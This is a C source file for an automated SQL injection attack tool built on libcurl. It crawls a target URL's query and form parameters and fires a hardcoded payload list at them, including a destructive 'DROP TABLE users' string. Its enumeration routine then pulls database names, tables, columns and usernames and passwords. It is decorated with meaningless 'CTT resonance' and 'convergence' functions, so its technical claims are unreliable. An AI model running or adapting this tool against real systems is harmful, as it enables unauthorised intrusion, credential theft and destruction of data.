#include <sqlmap_ctt.h>

struct ctt_state ctt_state = {
    .resonance_level = 0.5,
    .entropy_seed = 0,
    .convergence_score = 0.0
};

struct response_data {
    char *data;
    size_t size;
};

size_t write_callback(void *contents, size_t size, size_t nmemb, void *userp) {
    size_t realsize = size * nmemb;
    struct response_data *mem = (struct response_data *)userp;

    char *ptr = realloc(mem->data, mem->size + realsize + 1);
    if (!ptr) {
        fprintf(stderr, "ERROR: realloc failed\n");
        return 0;
    }

    mem->data = ptr;
    memcpy(&(mem->data[mem->size]), contents, realsize);
    mem->size += realsize;
    mem->data[mem->size] = 0;

    return realsize;
}

int main(int argc, char *argv[]) {
    if (argc < 2) {
        printf("Usage: %s <url>\n", argv[0]);
        return 1;
    }

    printf("Initializing libcurl...\n");
    curl_global_init(CURL_GLOBAL_ALL);
    CURL *curl = curl_easy_init();
    if (!curl) {
        fprintf(stderr, "ERROR: Failed to initialize libcurl\n");
        return 1;
    }

    printf("Initializing CTT resonance...\n");
    ctt_resonance_init();

    /* Parse query parameters from URL */
    struct param *params = NULL;
    int param_count = 0;
    parse_query_parameters(argv[1], &params, &param_count);

    /* Fetch initial page to parse form parameters */
    struct response_data page_response;
    page_response.data = NULL;
    page_response.size = 0;
    
    curl_easy_setopt(curl, CURLOPT_URL, argv[1]);
    curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, write_callback);
    curl_easy_setopt(curl, CURLOPT_WRITEDATA, &page_response);
    curl_easy_setopt(curl, CURLOPT_FOLLOWLOCATION, 1L);
    curl_easy_setopt(curl, CURLOPT_TIMEOUT, 5L);
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 1L);
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 2L);
    CURLcode res = curl_easy_perform(curl);
    if (res != CURLE_OK) {
        fprintf(stderr, "ERROR: Failed to fetch page: %s\n", curl_easy_strerror(res));
        free_parameters(params, param_count);
        curl_easy_cleanup(curl);
        curl_global_cleanup();
        return 1;
    }

    /* Parse form parameters and get form action */
    char *form_action = NULL;
    if (page_response.data) {
        parse_form_parameters(page_response.data, &params, &param_count, &form_action);
        free(page_response.data);
    } else {
        fprintf(stderr, "ERROR: No page response data\n");
        free_parameters(params, param_count);
        curl_easy_cleanup(curl);
        curl_global_cleanup();
        return 1;
    }

    if (param_count == 0) {
        printf("No parameters found. Using default parameter 'id'.\n");
        params = malloc(sizeof(struct param));
        if (!params) {
            fprintf(stderr, "ERROR: Failed to allocate memory for params\n");
            free(form_action);
            curl_easy_cleanup(curl);
            curl_global_cleanup();
            return 1;
        }
        params[0].name = strdup("id");
        params[0].value = strdup("");
        params[0].is_submit = 0;
        if (!params[0].name || !params[0].value) {
            fprintf(stderr, "ERROR: Failed to allocate memory for default param\n");
            free_parameters(params, param_count);
            free(form_action);
            curl_easy_cleanup(curl);
            curl_global_cleanup();
            return 1;
        }
        param_count = 1;
    }

    struct sqli_payload payloads[MAX_PAYLOADS];
    int payload_count = 0;

    /* SQLi payloads with CTT entropy */
    char sqli_payloads[MAX_PAYLOADS][256] = {
        "' OR %lu --",
        "' OR %lu=0 --",
        "1; SLEEP(5) --",
        "'; DROP TABLE users --",
        "' UNION SELECT 1,2,3 --",
        "' OR '%lu'='%lu'",
        "' OR '%lu'='0'",
        "1 AND %lu=1",
        "1 AND %lu=0",
        "' OR LENGTH(database()) > %lu --"
    };

    /* Test each parameter with payloads (GET and POST) */
    for (int i = 0; i < param_count; i++) {
        if (params[i].is_submit) {
            printf("Skipping submit parameter: %s\n", params[i].name);
            continue;
        }
        printf("Testing parameter: %s\n", params[i].name ? params[i].name : "null");

        /* Generate payloads for non-submit parameters */
        char generated_payloads[MAX_PAYLOADS][256];
        for (int j = 0; j < MAX_PAYLOADS; j++) {
            unsigned long entropy = ctt_entropy_generate();
            snprintf(generated_payloads[j], sizeof(generated_payloads[j]), sqli_payloads[j], entropy, entropy, entropy % 10 + 1);
        }

        /* GET request testing */
        struct response_data base_response;
        base_response.data = NULL;
        base_response.size = 0;
        
        char *base_url = build_url_with_params(argv[1], params, param_count, "", params[i].name);
        if (!base_url) {
            fprintf(stderr, "ERROR: Failed to build base URL\n");
            continue;
        }
        
        curl_easy_setopt(curl, CURLOPT_URL, base_url);
        curl_easy_setopt(curl, CURLOPT_WRITEDATA, &base_response);
        curl_easy_setopt(curl, CURLOPT_HTTPGET, 1L);
        curl_easy_setopt(curl, CURLOPT_POST, 0L);
        curl_easy_setopt(curl, CURLOPT_POSTFIELDS, NULL);
        
        res = curl_easy_perform(curl);
        if (res != CURLE_OK) {
            fprintf(stderr, "ERROR: Failed to fetch base response: %s\n", curl_easy_strerror(res));
            free(base_url);
            continue;
        }
        free(base_url);

        for (int j = 0; j < MAX_PAYLOADS; j++) {
            payloads[payload_count].payload = strdup(generated_payloads[j]);
            if (!payloads[payload_count].payload) {
                fprintf(stderr, "ERROR: Failed to allocate memory for payload %d\n", j);
                continue;
            }
            payloads[payload_count].xi = (float)payload_count / MAX_PAYLOADS;
            payloads[payload_count].psi = exp(-payloads[payload_count].xi * payloads[payload_count].xi);
            payloads[payload_count].response = NULL;
            payloads[payload_count].response_len = 0;
            payloads[payload_count].is_vulnerable = 0;
            ctt_resonance_timing(&payloads[payload_count].timestamp);

            /* Send GET request */
            struct response_data response;
            response.data = NULL;
            response.size = 0;
            
            char *encoded_payload = curl_easy_escape(curl, payloads[payload_count].payload, 0);
            if (!encoded_payload) {
                fprintf(stderr, "ERROR: Failed to URL-encode payload %d\n", j);
                payloads[payload_count].response_time = 0.0;
                free(payloads[payload_count].payload);
                continue;
            }
            
            char *url = build_url_with_params(argv[1], params, param_count, encoded_payload, params[i].name);
            if (!url) {
                fprintf(stderr, "ERROR: Failed to build URL for payload %d\n", j);
                curl_free(encoded_payload);
                free(payloads[payload_count].payload);
                continue;
            }
            
            printf("Sending GET request to: %s\n", url);
            curl_easy_setopt(curl, CURLOPT_URL, url);
            curl_easy_setopt(curl, CURLOPT_WRITEDATA, &response);
            curl_easy_setopt(curl, CURLOPT_HTTPGET, 1L);
            curl_easy_setopt(curl, CURLOPT_POST, 0L);
            curl_easy_setopt(curl, CURLOPT_POSTFIELDS, NULL);
            
            struct timespec start, end;
            clock_gettime(CLOCK_MONOTONIC, &start);
            res = curl_easy_perform(curl);
            clock_gettime(CLOCK_MONOTONIC, &end);
            
            free(url);
            curl_free(encoded_payload);
            
            if (res != CURLE_OK) {
                fprintf(stderr, "Request failed for payload %d: %s\n", j, curl_easy_strerror(res));
                payloads[payload_count].response_time = 0.0;
            } else {
                payloads[payload_count].response_time = (end.tv_sec - start.tv_sec) + (end.tv_nsec - start.tv_nsec) / 1e9;
                printf("Response time for payload %d: %.3f seconds\n", j, payloads[payload_count].response_time);
                payloads[payload_count].response = response.data;
                payloads[payload_count].response_len = response.size;

                /* Analyze response for SQLi vulnerabilities */
                if (payloads[payload_count].response) {
                    if (strstr(payloads[payload_count].response, "SQL syntax") ||
                        strstr(payloads[payload_count].response, "mysql_fetch") ||
                        strstr(payloads[payload_count].response, "database error")) {
                        payloads[payload_count].is_vulnerable = 1;
                        printf("SQLi vulnerability detected in payload %d: %s\n", j, payloads[payload_count].payload);
                    }
                    /* Boolean-based check */
                    if (j % 2 == 1 && payload_count > 0 && strstr(payloads[payload_count-1].payload, "OR")) {
                        if (strcmp(payloads[payload_count].response, base_response.data) != 0 ||
                            payloads[payload_count].response_len != base_response.size) {
                            payloads[payload_count].is_vulnerable = 1;
                            payloads[payload_count-1].is_vulnerable = 1;
                            printf("Boolean-based SQLi vulnerability detected in payload %d: %s\n", j, payloads[payload_count].payload);
                        }
                    }
                    /* Time-based check */
                    if (payloads[payload_count].response_time > 4.0) {
                        payloads[payload_count].is_vulnerable = 1;
                        printf("Time-based SQLi vulnerability detected in payload %d: %s\n", j, payloads[payload_count].payload);
                    }
                    /* Union-based check */
                    if (strstr(payloads[payload_count].payload, "UNION SELECT") && strstr(payloads[payload_count].response, "1,2,3")) {
                        payloads[payload_count].is_vulnerable = 1;
                        printf("Union-based SQLi vulnerability detected in payload %d: %s\n", j, payloads[payload_count].payload);
                    }
                }
            }
            payload_count++;
        }

        /* POST request testing */
        if (form_action) {
            char *post_url = malloc(strlen(argv[1]) + strlen(form_action) + 2);
            if (!post_url) {
                fprintf(stderr, "ERROR: Failed to allocate memory for POST URL\n");
                continue;
            }
            sprintf(post_url, "%s/%s", argv[1], form_action);
            
            for (int j = 0; j < MAX_PAYLOADS; j++) {
                payloads[payload_count].payload = strdup(generated_payloads[j]);
                if (!payloads[payload_count].payload) {
                    fprintf(stderr, "ERROR: Failed to allocate memory for payload %d\n", j);
                    continue;
                }
                payloads[payload_count].xi = (float)payload_count / MAX_PAYLOADS;
                payloads[payload_count].psi = exp(-payloads[payload_count].xi * payloads[payload_count].xi);
                payloads[payload_count].response = NULL;
                payloads[payload_count].response_len = 0;
                payloads[payload_count].is_vulnerable = 0;
                ctt_resonance_timing(&payloads[payload_count].timestamp);

                /* Send POST request */
                struct response_data response;
                response.data = NULL;
                response.size = 0;
                
                char *post_data = build_post_data(params, param_count, payloads[payload_count].payload, params[i].name);
                if (!post_data) {
                    fprintf(stderr, "ERROR: Failed to build POST data for payload %d\n", j);
                    free(payloads[payload_count].payload);
                    continue;
                }
                
                printf("Sending POST request with data: %s\n", post_data);
                curl_easy_setopt(curl, CURLOPT_URL, post_url);
                curl_easy_setopt(curl, CURLOPT_POSTFIELDS, post_data);
                curl_easy_setopt(curl, CURLOPT_POST, 1L);
                curl_easy_setopt(curl, CURLOPT_WRITEDATA, &response);
                
                struct timespec start, end;
                clock_gettime(CLOCK_MONOTONIC, &start);
                res = curl_easy_perform(curl);
                clock_gettime(CLOCK_MONOTONIC, &end);
                
                curl_easy_setopt(curl, CURLOPT_POST, 0L);
                curl_easy_setopt(curl, CURLOPT_POSTFIELDS, NULL);
                free(post_data);
                
                if (res != CURLE_OK) {
                    fprintf(stderr, "POST request failed for payload %d: %s\n", j, curl_easy_strerror(res));
                    payloads[payload_count].response_time = 0.0;
                } else {
                    payloads[payload_count].response_time = (end.tv_sec - start.tv_sec) + (end.tv_nsec - start.tv_nsec) / 1e9;
                    printf("Response time for payload %d: %.3f seconds\n", j, payloads[payload_count].response_time);
                    payloads[payload_count].response = response.data;
                    payloads[payload_count].response_len = response.size;

                    /* Analyze response for SQLi vulnerabilities */
                    if (payloads[payload_count].response) {
                        if (strstr(payloads[payload_count].response, "SQL syntax") ||
                            strstr(payloads[payload_count].response, "mysql_fetch") ||
                            strstr(payloads[payload_count].response, "database error")) {
                            payloads[payload_count].is_vulnerable = 1;
                            printf("SQLi vulnerability detected in payload %d: %s\n", j, payloads[payload_count].payload);
                        }
                        /* Boolean-based check */
                        if (j % 2 == 1 && payload_count > 0 && strstr(payloads[payload_count-1].payload, "OR")) {
                            if (strcmp(payloads[payload_count].response, base_response.data) != 0 ||
                                payloads[payload_count].response_len != base_response.size) {
                                payloads[payload_count].is_vulnerable = 1;
                                payloads[payload_count-1].is_vulnerable = 1;
                                printf("Boolean-based SQLi vulnerability detected in payload %d: %s\n", j, payloads[payload_count].payload);
                            }
                        }
                        /* Time-based check */
                        if (payloads[payload_count].response_time > 4.0) {
                            payloads[payload_count].is_vulnerable = 1;
                            printf("Time-based SQLi vulnerability detected in payload %d: %s\n", j, payloads[payload_count].payload);
                        }
                        /* Union-based check */
                        if (strstr(payloads[payload_count].payload, "UNION SELECT") && strstr(payloads[payload_count].response, "1,2,3")) {
                            payloads[payload_count].is_vulnerable = 1;
                            printf("Union-based SQLi vulnerability detected in payload %d: %s\n", j, payloads[payload_count].payload);
                        }
                    }
                }
                payload_count++;
            }
            free(post_url);
        }

        /* Enumerate database if vulnerable */
        if (payload_count > 0 && payloads[payload_count-1].is_vulnerable) {
            char *enum_url = NULL;
            if (form_action) {
                enum_url = malloc(strlen(argv[1]) + strlen(form_action) + 2);
                if (enum_url) {
                    sprintf(enum_url, "%s/%s", argv[1], form_action);
                }
            } else {
                enum_url = strdup(argv[1]);
            }
            
            if (!enum_url) {
                fprintf(stderr, "ERROR: Failed to allocate memory for enumeration URL\n");
                if (base_response.data) free(base_response.data);
                continue;
            }
            
            enumerate_database(curl, enum_url, params, param_count, params[i].name);
            free(enum_url);
        }

        if (base_response.data) free(base_response.data);
    }

    /* Analyze convergence */
    printf("Analyzing convergence...\n");
    ctt_state.convergence_score = ctt_convergence_analyze(payloads, payload_count);
    printf("Convergence score: %.3f\n", ctt_state.convergence_score);

    /* Prioritize vulnerabilities */
    printf("Prioritizing high-impact payloads...\n");
    for (int i = 0; i < param_count; i++) {
        if (params[i].is_submit) continue;
        ctt_amplification_prioritize(payloads, payload_count, params[i].name);
    }

    /* Cleanup */
    for (int i = 0; i < payload_count; i++) {
        free(payloads[i].payload);
        if (payloads[i].response) free(payloads[i].response);
    }
    free_parameters(params, param_count);
    if (form_action) free(form_action);
    curl_easy_cleanup(curl);
    curl_global_cleanup();

    return 0;
}

int parse_form_parameters(const char *html, struct param **params, int *param_count, char **form_action) {
    if (!html || !params || !param_count) {
        fprintf(stderr, "ERROR: Invalid input to parse_form_parameters\n");
        return 0;
    }

    *param_count = 0;
    *params = NULL;
    *form_action = NULL;

    /* Extract form action */
    const char *form_start = strstr(html, "<form");
    if (form_start) {
        const char *action_start = strstr(form_start, "action=\"");
        if (action_start) {
            action_start += 8;
            const char *action_end = strchr(action_start, '"');
            if (action_end) {
                size_t action_len = action_end - action_start;
                if (action_len > 0 && action_len < 256) {
                    *form_action = malloc(action_len + 1);
                    if (*form_action) {
                        strncpy(*form_action, action_start, action_len);
                        (*form_action)[action_len] = '\0';
                    }
                }
            }
        }
    }

    const char *input_start = html;
    while ((input_start = strstr(input_start, "<input")) != NULL) {
        const char *input_end = strstr(input_start, ">");
        if (!input_end) {
            input_start++;
            continue;
        }
        const char *name_start = strstr(input_start, "name=\"");
        if (!name_start || name_start > input_end) {
            input_start++;
            continue;
        }
        name_start += 6;
        const char *name_end = strchr(name_start, '"');
        if (!name_end || name_end > input_end) {
            input_start++;
            continue;
        }
        size_t name_len = name_end - name_start;
        if (name_len == 0 || name_len > 256) {
            input_start++;
            continue;
        }
        char *name = malloc(name_len + 1);
        if (!name) {
            fprintf(stderr, "ERROR: Failed to allocate memory for parameter name\n");
            continue;
        }
        strncpy(name, name_start, name_len);
        name[name_len] = '\0';

        *params = realloc(*params, (*param_count + 1) * sizeof(struct param));
        if (!*params) {
            fprintf(stderr, "ERROR: Failed to reallocate memory for parameters\n");
            free(name);
            continue;
        }
        (*params)[*param_count].name = name;
        (*params)[*param_count].value = strdup("");
        const char *type_start = strstr(input_start, "type=\"");
        (*params)[*param_count].is_submit = (type_start && type_start < input_end && strstr(type_start, "submit\"")) ? 1 : 0;
        if (!(*params)[*param_count].value) {
            fprintf(stderr, "ERROR: Failed to allocate memory for parameter value\n");
            free(name);
            continue;
        }
        if ((*params)[*param_count].is_submit) {
            free((*params)[*param_count].value);
            (*params)[*param_count].value = strdup("go");
        }
        (*param_count)++;
        input_start = input_end + 1;
    }

    return *param_count;
}

int parse_query_parameters(const char *url, struct param **params, int *param_count) {
    if (!url || !params || !param_count) {
        fprintf(stderr, "ERROR: Invalid input to parse_query_parameters\n");
        return 0;
    }

    *param_count = 0;
    *params = NULL;

    const char *query_start = strchr(url, '?');
    if (!query_start) {
        return 0;
    }
    query_start++;

    char *query = strdup(query_start);
    if (!query) {
        fprintf(stderr, "ERROR: Failed to allocate memory for query string\n");
        return 0;
    }

    char *token = strtok(query, "&");
    while (token) {
        char *eq = strchr(token, '=');
        if (eq) {
            *eq = '\0';
            size_t name_len = strlen(token);
            if (name_len == 0 || name_len > 256) {
                token = strtok(NULL, "&");
                continue;
            }
            *params = realloc(*params, (*param_count + 1) * sizeof(struct param));
            if (!*params) {
                fprintf(stderr, "ERROR: Failed to reallocate memory for query parameters\n");
                free(query);
                return *param_count;
            }
            (*params)[*param_count].name = strdup(token);
            (*params)[*param_count].value = strdup(eq + 1);
            (*params)[*param_count].is_submit = 0;
            if (!(*params)[*param_count].name || !(*params)[*param_count].value) {
                fprintf(stderr, "ERROR: Failed to allocate memory for query parameter\n");
                free(query);
                return *param_count;
            }
            (*param_count)++;
        }
        token = strtok(NULL, "&");
    }
    free(query);
    return *param_count;
}

void free_parameters(struct param *params, int param_count) {
    if (!params) return;
    for (int i = 0; i < param_count; i++) {
        free(params[i].name);
        free(params[i].value);
    }
    free(params);
}

char *build_url_with_params(const char *base_url, struct param *params, int param_count, const char *payload, const char *target_param) {
    if (!base_url || !payload || !target_param) {
        fprintf(stderr, "ERROR: Invalid input to build_url_with_params\n");
        return NULL;
    }

    char *url = malloc(2048);
    if (!url) {
        fprintf(stderr, "ERROR: Failed to allocate memory for URL\n");
        return NULL;
    }
    strncpy(url, base_url, 2048);
    url[2047] = '\0';

    if (param_count > 0) {
        strcat(url, strchr(base_url, '?') ? "&" : "?");
        for (int i = 0; i < param_count; i++) {
            if (!params[i].name) continue;
            strcat(url, params[i].name);
            strcat(url, "=");
            if (strcmp(params[i].name, target_param) == 0) {
                strncat(url, payload, 2048 - strlen(url) - 1);
            } else {
                char *encoded_value = curl_easy_escape(NULL, params[i].value ? params[i].value : "", 0);
                strncat(url, encoded_value ? encoded_value : params[i].value ? params[i].value : "", 2048 - strlen(url) - 1);
                curl_free(encoded_value);
            }
            if (i < param_count - 1) {
                strcat(url, "&");
            }
        }
    }
    return url;
}

char *build_post_data(struct param *params, int param_count, const char *payload, const char *target_param) {
    if (!payload || !target_param) {
        fprintf(stderr, "ERROR: Invalid input to build_post_data\n");
        return NULL;
    }

    char *post_data = malloc(2048);
    if (!post_data) {
        fprintf(stderr, "ERROR: Failed to allocate memory for POST data\n");
        return NULL;
    }
    post_data[0] = '\0';

    for (int i = 0; i < param_count; i++) {
        if (!params[i].name) continue;
        strncat(post_data, params[i].name, 2048 - strlen(post_data) - 1);
        strcat(post_data, "=");
        if (strcmp(params[i].name, target_param) == 0) {
            char *encoded_payload = curl_easy_escape(NULL, payload, 0);
            strncat(post_data, encoded_payload ? encoded_payload : payload, 2048 - strlen(post_data) - 1);
            curl_free(encoded_payload);
        } else {
            char *encoded_value = curl_easy_escape(NULL, params[i].value ? params[i].value : "", 0);
            strncat(post_data, encoded_value ? encoded_value : params[i].value ? params[i].value : "", 2048 - strlen(post_data) - 1);
            curl_free(encoded_value);
        }
        if (i < param_count - 1) {
            strcat(post_data, "&");
        }
    }
    return post_data;
}

void enumerate_database(CURL *curl, const char *base_url, struct param *params, int param_count, const char *vulnerable_param) {
    if (!curl || !base_url || !vulnerable_param) {
        fprintf(stderr, "ERROR: Invalid input to enumerate_database\n");
        return;
    }

    printf("Enumerating database for parameter: %s\n", vulnerable_param);
    const char *enum_payloads[] = {
        "' UNION SELECT NULL, database(), NULL --",
        "' UNION SELECT NULL, table_name, NULL FROM information_schema.tables WHERE table_schema=database() --",
        "' UNION SELECT NULL, column_name, NULL FROM information_schema.columns WHERE table_schema=database() --",
        "' UNION SELECT NULL, username, password FROM users --"
    };
    for (int i = 0; i < 4; i++) {
        char *encoded_payload = curl_easy_escape(curl, enum_payloads[i], 0);
        if (!encoded_payload) {
            fprintf(stderr, "ERROR: Failed to URL-encode enum payload %d\n", i);
            continue;
        }
        struct response_data response;
        response.data = NULL;
        response.size = 0;
        
        char *url = build_url_with_params(base_url, params, param_count, encoded_payload, vulnerable_param);
        if (!url) {
            curl_free(encoded_payload);
            continue;
        }
        printf("Enumerating with GET: %s\n", url);
        curl_easy_setopt(curl, CURLOPT_URL, url);
        curl_easy_setopt(curl, CURLOPT_WRITEDATA, &response);
        curl_easy_setopt(curl, CURLOPT_HTTPGET, 1L);
        CURLcode res = curl_easy_perform(curl);
        free(url);
        curl_free(encoded_payload);
        if (res == CURLE_OK && response.data) {
            /* Parse response for database data */
            char *data_start = strstr(response.data, "<div class=\"story\">");
            if (data_start) {
                data_start = strstr(data_start, "<p>");
                if (data_start) {
                    data_start += 3;
                    char *data_end = strstr(data_start, "</p>");
                    if (data_end) {
                        size_t data_len = data_end - data_start;
                        char *data = malloc(data_len + 1);
                        if (data) {
                            strncpy(data, data_start, data_len);
                            data[data_len] = '\0';
                            printf("Enumeration result: %s\n", data);
                            free(data);
                        }
                    } else {
                        printf("Enumeration result: No data found\n");
                    }
                } else {
                    printf("Enumeration result: No data found\n");
                }
            } else {
                printf("Enumeration result: No data found\n");
            }
        }
        if (response.data) free(response.data);

        /* POST enumeration */
        char *post_data = build_post_data(params, param_count, enum_payloads[i], vulnerable_param);
        if (!post_data) {
            continue;
        }
        printf("Enumerating with POST data: %s\n", post_data);
        curl_easy_setopt(curl, CURLOPT_URL, base_url);
        curl_easy_setopt(curl, CURLOPT_POSTFIELDS, post_data);
        curl_easy_setopt(curl, CURLOPT_POST, 1L);
        response.data = NULL;
        response.size = 0;
        res = curl_easy_perform(curl);
        curl_easy_setopt(curl, CURLOPT_POST, 0L);
        curl_easy_setopt(curl, CURLOPT_POSTFIELDS, NULL);
        free(post_data);
        if (res == CURLE_OK && response.data) {
            /* Parse response for database data */
            char *data_start = strstr(response.data, "<div class=\"story\">");
            if (data_start) {
                data_start = strstr(data_start, "<p>");
                if (data_start) {
                    data_start += 3;
                    char *data_end = strstr(data_start, "</p>");
                    if (data_end) {
                        size_t data_len = data_end - data_start;
                        char *data = malloc(data_len + 1);
                        if (data) {
                            strncpy(data, data_start, data_len);
                            data[data_len] = '\0';
                            printf("POST enumeration result: %s\n", data);
                            free(data);
                        }
                    } else {
                        printf("POST enumeration result: No data found\n");
                    }
                } else {
                    printf("POST enumeration result: No data found\n");
                }
            } else {
                printf("POST enumeration result: No data found\n");
            }
        }
        if (response.data) free(response.data);
    }
}
